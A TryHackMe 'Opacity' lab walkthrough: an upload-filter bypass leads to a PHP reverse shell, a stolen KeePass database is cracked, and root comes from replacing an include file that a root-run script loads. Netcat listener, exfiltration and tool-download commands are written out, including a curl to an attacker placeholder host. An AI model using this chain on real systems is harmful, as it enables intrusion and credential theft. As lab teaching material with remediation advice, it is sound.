# Opacity — TryHackMe Walkthrough

A walkthrough of the **Opacity** room on TryHackMe, covering network reconnaissance, web directory enumeration, an unrestricted or insufficiently validated upload path in the `/cloud/` application, and initial access through an uploaded PHP reverse shell. After obtaining a shell as `www-data`, a KeePass database (`dataset.kdbx`) is discovered in `/opt`. The database is transferred to the attacking machine, converted with `keepass2john`, and cracked with John the Ripper. The recovered KeePass password reveals credentials used to SSH into the `sysadmin` account. Local enumeration then identifies a root-executed PHP backup script that includes `scripts/lib/backup.inc.php`. Because the `sysadmin` user can modify a copy of that include file and replace the original, the scheduled privileged execution can be abused to obtain a root reverse shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, and flags are lab-specific. Recovered secrets are intentionally omitted.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Opacity |
| Difficulty | Easy |
| Operating System | Linux — Ubuntu (kernel shown as 5.4.0-139-generic) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80), NetBIOS/SMB (139, 445) |
| Web Server | Apache 2.4.41 (Ubuntu) |
| Initial Access | `/cloud/` upload → PHP reverse shell |
| Initial User | `www-data` |
| Credential Discovery | KeePass database (`dataset.kdbx`) |
| User Access | `sysadmin` |
| Privilege Escalation | Root-executed PHP script with replaceable `backup.inc.php` include |
| Final Access | Root |

## Scope

The assessment covers the exposed SSH, HTTP, and SMB-related services; web content discovery; the file-upload functionality under `/cloud/`; transfer and cracking of the KeePass database found in `/opt`; SSH authentication as `sysadmin`; and local privilege escalation through a PHP include file used by a privileged backup script. The walkthrough follows the evidence and sequence in the supplied report.

## Objectives

- Enumerate the target's exposed services and identify the web server.
- Discover web paths with Gobuster.
- Inspect the `/cloud/` upload functionality and its file-validation weakness.
- Upload and trigger a PHP reverse shell to obtain access as `www-data`.
- Locate `dataset.kdbx` in `/opt`.
- Transfer the KeePass database to the attacking machine.
- Extract the database hash with `keepass2john` and crack it with John the Ripper.
- Open the KeePass database and recover the `sysadmin` credentials.
- Connect over SSH and retrieve `local.txt`.
- Run LinPEAS and inspect the root-readable script identified in `/home/sysadmin/scripts/`.
- Understand how `script.php` includes `lib/backup.inc.php`.
- Replace the included file with a controlled PHP payload and wait for the privileged script execution.
- Verify root access and retrieve `/root/proof.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `Apache` · `PHP` · `File Upload Testing` · `Netcat` · `curl` · `KeePass` · `keepass2john` · `John the Ripper` · `SSH` · `LinPEAS` · `Linux Enumeration` · `Cron / Scheduled Tasks` · `PHP Include`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster web enumeration
        |
        v
Discover /cloud/ upload application
        |
        v
Bypass upload validation with crafted filename
        |
        v
Upload and trigger PHP reverse shell
        |
        v
Initial shell as www-data
        |
        v
Find /opt/dataset.kdbx
        |
        v
Transfer KeePass database to attacker
        |
        v
keepass2john + John the Ripper
        |
        v
Open database and recover sysadmin credentials
        |
        v
SSH as sysadmin
        |
        v
Retrieve local.txt
        |
        v
LinPEAS identifies privileged PHP script
        |
        v
script.php includes lib/backup.inc.php
        |
        v
Replace included file with PHP reverse-shell payload
        |
        v
Privileged scheduled execution
        |
        v
Root shell and /root/proof.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22`, HTTP on port `80`, and NetBIOS/SMB services on ports `139` and `445`. The HTTP service is Apache `2.4.41` on Ubuntu.

![Opacity walkthrough evidence 01](assets/opacity-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the HTTP service with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/cloud/` application, which presents a file-upload interface.

![Opacity walkthrough evidence 02](assets/opacity-stage-02.png)

### 3. Initial Access — File Upload Validation Bypass

The `/cloud/` page allows users to upload files. The report demonstrates bypassing the application's filename/extension validation by appending `#.jpg` to a PHP reverse-shell filename, for example `shell.php#.jpg`.

This is a lab-specific validation weakness. The browser's upload form and the resulting uploaded-file link are shown in the next evidence images.

First, start a Netcat listener on the attacking machine using the port configured in the PHP payload:

```bash
nc -nvlp 1234
```

![Opacity walkthrough evidence 03](assets/opacity-stage-03.png)

Prepare the PHP reverse-shell file and use the crafted filename when submitting it through the upload form. Configure the callback IP and port to match the attacking machine's reachable TryHackMe VPN address and listener.

![Opacity walkthrough evidence 04](assets/opacity-stage-04.png)

The application returns a link to the uploaded file, indicating that the upload was accepted.

![Opacity walkthrough evidence 05](assets/opacity-stage-05.png)

Open the uploaded file to trigger its PHP execution. When the callback arrives, verify the shell identity:

```bash
whoami
id
```

The report confirms an initial shell as `www-data`.

![Opacity walkthrough evidence 06](assets/opacity-stage-06.png)

### 4. Locate the KeePass Database

Enumerate the filesystem and inspect `/opt`:

```bash
cd /opt
ls -la
```

The report discovers `dataset.kdbx`, a KeePass password database.

![Opacity walkthrough evidence 07](assets/opacity-stage-07.png)

### 5. Transfer `dataset.kdbx` to the Attacking Machine

The report starts a temporary Python HTTP server on the compromised host so the database can be downloaded from Kali. From the target shell:

```bash
cd /opt
python3 -m http.server 4444
```

![Opacity walkthrough evidence 08](assets/opacity-stage-08.png)

On the attacking machine, download the database:

```bash
wget http://<TARGET_IP>:4444/dataset.kdbx
```

Alternatively, use `curl`:

```bash
curl -O http://<TARGET_IP>:4444/dataset.kdbx
```

![Opacity walkthrough evidence 09](assets/opacity-stage-09.png)

### 6. Extract and Crack the KeePass Hash

Convert the KeePass database into a John-compatible hash:

```bash
keepass2john dataset.kdbx > keepasshash.txt
```

Use John the Ripper with the lab wordlist:

```bash
john --wordlist=<WORDLIST_PATH> keepasshash.txt
```

Display the recovered password:

```bash
john --show keepasshash.txt
```

The report shows John recovering the database password. The password itself is omitted from this public write-up.

![Opacity walkthrough evidence 10](assets/opacity-stage-10.png)

### 7. Open the KeePass Database and Recover Credentials

Open the database using KeeWeb:

- [KeeWeb — Online KeePass-compatible password manager](https://app.keeweb.info/)

Load `dataset.kdbx` and enter the password recovered by John. The report shows an entry containing the credentials used for the `sysadmin` account.

![Opacity walkthrough evidence 11](assets/opacity-stage-11.png)

Do not copy the recovered password into the repository or commit the database file. Treat both as sensitive assessment artifacts.

### 8. SSH Access as `sysadmin`

Connect to the target using the credentials recovered from the KeePass database:

```bash
ssh sysadmin@<TARGET_IP>
```

The report shows a successful SSH login as `sysadmin`.

![Opacity walkthrough evidence 12](assets/opacity-stage-12.png)

### 9. Retrieve the User Flag

Inspect the home directory and read the user flag:

```bash
whoami
ls -la
cat local.txt
```

The report records the contents of `local.txt` in the `sysadmin` home directory.

![Opacity walkthrough evidence 13](assets/opacity-stage-13.png)

### 10. Local Enumeration with LinPEAS

Transfer LinPEAS to the target using a temporary HTTP server on the attacking machine, then download it from the SSH session:

```bash
curl http://<ATTACKER_IP>:8000/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

The report's LinPEAS output highlights a root-owned PHP script under `/home/sysadmin/scripts/` that is readable by `sysadmin`.

![Opacity walkthrough evidence 14](assets/opacity-stage-14.png)

### 11. Inspect the Privileged PHP Script

The report identifies the root-owned script:

```text
/home/sysadmin/scripts/script.php
```

It then inspects the script and finds that it includes another file using PHP's `require_once()` function:

```php
require_once('lib/backup.inc.php');
```

`require_once()` loads and evaluates the referenced PHP file as part of the script. The security issue is that the included file is part of a privileged execution path and can be replaced through the writable `sysadmin` home-directory workflow shown in the report.

![Opacity walkthrough evidence 15](assets/opacity-stage-15.png)

The report explains the role of `require_once()` and shows the contents of `script.php`, including its backup operation and cleanup of files in the web upload directory.

![Opacity walkthrough evidence 16](assets/opacity-stage-16.png)

The `scripts` directory contains `script.php` and the `lib` directory. The report's file-permission evidence indicates that the `sysadmin` user can work with a copy of the include file in its home directory.

![Opacity walkthrough evidence 17](assets/opacity-stage-17.png)

### 12. Prepare a Replacement Include File

Copy the original include file into the writable `sysadmin` home directory:

```bash
cp /home/sysadmin/scripts/lib/backup.inc.php ~/
```

Edit the copied file and add the PHP reverse-shell payload, using the attacking machine's reachable callback IP and the listener port selected for this stage.

```bash
nano ~/backup.inc.php
```

The report shows the modified PHP include file with the reverse-shell command.

![Opacity walkthrough evidence 18](assets/opacity-stage-18.png)

### 13. Verify the Modified Include File

Review the edited file to confirm that the intended PHP payload has been added and that the file remains syntactically valid.

![Opacity walkthrough evidence 19](assets/opacity-stage-19.png)

The report then checks the prepared replacement file before copying it back into the privileged script's include location.

![Opacity walkthrough evidence 20](assets/opacity-stage-20.png)

### 14. Replace the Original Include and Start the Listener

Start a Netcat listener on the callback port used in the PHP payload:

```bash
nc -nvlp 9999
```

The report removes the original `backup.inc.php` file and copies the modified version into the `scripts/lib/` directory:

```bash
rm ~/scripts/lib/backup.inc.php
cp ~/backup.inc.php ~/scripts/lib/backup.inc.php
```

Use the exact paths and permissions observed in the lab. The key condition is that the privileged PHP script later includes the attacker-controlled replacement file.

![Opacity walkthrough evidence 21](assets/opacity-stage-21.png)

The next screenshot records the removal of the original include and placement of the replacement file.

![Opacity walkthrough evidence 22](assets/opacity-stage-22.png)
![Opacity walkthrough evidence 23](assets/opacity-stage-23.png)

### 15. Verify Root Access and Retrieve the Proof

The report shows that the privileged script executes the replaced include and triggers the reverse-shell callback. After the listener receives the connection, verify the account:

```bash
whoami
id
```

The final screenshot confirms a root shell and reads the proof file:

```bash
cat /root/proof.txt
```



![Opacity walkthrough evidence 24](assets/opacity-stage-24.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| File-upload validation can be bypassed using a crafted filename | High | Allows a PHP file to be accepted and executed, leading to initial access |
| KeePass database exposed in `/opt` | High | Enables offline password recovery and discovery of account credentials |
| Recovered KeePass credentials permit SSH access as `sysadmin` | High | Provides authenticated access to the host |
| Root-executed PHP script includes a replaceable file | Critical | Allows an unprivileged user to influence code executed in a privileged context |
| Writable include-file path in a privileged execution chain | Critical | Enables a reverse shell with root privileges when the scheduled script runs |

## Remediation Recommendations

- Validate uploaded files using content inspection and strict allowlists, not only filename extensions.
- Store uploads outside the web root and disable server-side script execution in upload directories.
- Generate server-side filenames and reject path separators, control characters, and ambiguous filename suffixes.
- Restrict access to password databases and never store them in locations readable by compromised service accounts.
- Use strong, unique passwords for KeePass databases and protect database backups with appropriate access controls.
- Rotate credentials exposed during the assessment and avoid reusing passwords between services.
- Ensure privileged scripts and every file they include are owned by root and not writable by unprivileged users.
- Use absolute paths for PHP includes and keep privileged code outside user-writable directories.
- Avoid running scheduled tasks that load code from directories writable by service or standard users.
- Review cron jobs and scheduled tasks for unsafe file ownership, permissions, and include paths.
- Monitor changes to privileged scripts, PHP include files, and unexpected outbound connections from scheduled processes.

## References

- [TryHackMe — Opacity](https://tryhackme.com/room/opacity)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [KeeWeb](https://app.keeweb.info/)
- [John the Ripper](https://www.openwall.com/john/)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)
- [PHP — require_once](https://www.php.net/manual/en/function.require-once.php)

---

*All 24 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX evidence order: Nmap, Gobuster, listener, upload form, uploaded-file link, initial shell, KeePass discovery, target-side HTTP server, database download, John cracking, KeePass credential entry, SSH login, user flag, LinPEAS, privileged script discovery, `require_once()` explanation and script source, file-copy/edit steps, replacement verification, listener and include replacement, and root proof. Commands are copyable; target and callback addresses use placeholders, and recovered credentials are omitted.*
